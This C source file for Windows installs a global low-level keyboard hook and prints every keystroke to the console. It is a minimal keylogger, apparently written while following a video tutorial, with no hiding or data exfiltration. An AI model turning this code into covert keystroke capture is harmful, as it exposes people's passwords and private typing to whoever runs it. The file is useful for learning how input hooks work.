#include <stdio.h>
#include <windows.h>
/* https://www.youtube.com/watch?v=O7SQgmwzkyE 25:40 */

LRESULT hook_proc(int code, WPARAM wParam, LPARAM lParam){

    KBDLLHOOKSTRUCT *pkey = (KBDLLHOOKSTRUCT *) lParam;
    if (wParam == WM_KEYDOWN)
    {
        switch(pkey->vkCode){
            case VK_BACK:
                printf("[BACKSPACE]");
                break;
            case VK_SPACE:
                printf(" ");
                break;
            case VK_SHIFT:
                printf("(SHIFT)");
                break;
            case VK_RETURN:
                printf("(ENTER)");
                break;
            default:
                printf("%c", pkey->vkCode);
                break;
        }
    }
    
    return CallNextHookEx(NULL, code, wParam, lParam);
}

int main(){

    HHOOK hhook = SetWindowsHookExA(WH_KEYBOARD_LL, hook_proc, NULL,0);

    if(hhook==NULL){
        printf("Hook wasnt installed\n");
    }
    printf("Hook was installed\n");

    MSG msg;
    while((GetMessage(&msg,NULL,0,0)) != 0){
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }
}